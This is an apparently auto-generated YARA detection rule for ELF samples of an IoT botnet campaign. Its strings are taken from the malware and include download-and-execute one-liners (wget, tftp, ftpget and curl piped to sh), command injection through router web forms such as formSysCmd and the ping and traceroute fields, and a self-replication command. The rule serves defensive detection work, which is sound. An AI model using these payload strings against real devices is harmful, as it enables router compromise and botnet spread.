rule Sightlines_host_ad432cf3_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign host-ad432cf3"
        date = "2026-12-11"
        campaign = "host-ad432cf3"
        family = ""
        hash = "00db41c931035557d967b4d9b695245db44c04ad10d314536a4afd06822758d1"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/host-ad432cf3.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "traceAddr=%%3A%%3A1&trys=3&timeout=30&datasize=%s&maxhop=1&wanif=65535&go=+Go&submit-url=%%2Ftracert" ascii
        $s1 = "pingAddr=%s&wanif=65535&go=+Ping&submit-url=%%2Fping6.asp" ascii
        $s2 = "GET /boaform/adminformLogout//boaform/admin/login.asp HTTP/1.0" ascii
        $s3 = "/bin/busybox chmod +x .d; ./.d; ./dvrHelper selfrep" ascii
        $s4 = "POST /boaform/adminformLogout//boaform/admin/formSaveConfig HTTP/1.0" ascii
        $s5 = "/bin/busybox wget http://%s/wget.sh -O- | sh;/bin/busybox tftp -g %s -r tftp.sh -l- | sh;/bin/busybo" ascii
        $s6 = "submit-url=%%2Fsyscmd.asp&sysCmd=%s&save=&adsldbg=0" ascii
        $s7 = "x ftpget %s ftpget.sh ftpget.sh && sh ftpget.sh;curl http://%s/curl.sh -o- | sh" ascii
        $s8 = "/etc/systemd/system/multi-user.target.wants/nb-%s.service" ascii
        $s9 = "/socket.io/?EIO=4&transport=websocket" ascii
        $s10 = "/boaform/adminformLogout//boaform/admin/formTracert6" ascii
        $s11 = "/boaform/adminformLogout//boaform/admin/formSysCmd" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 12 of them
}
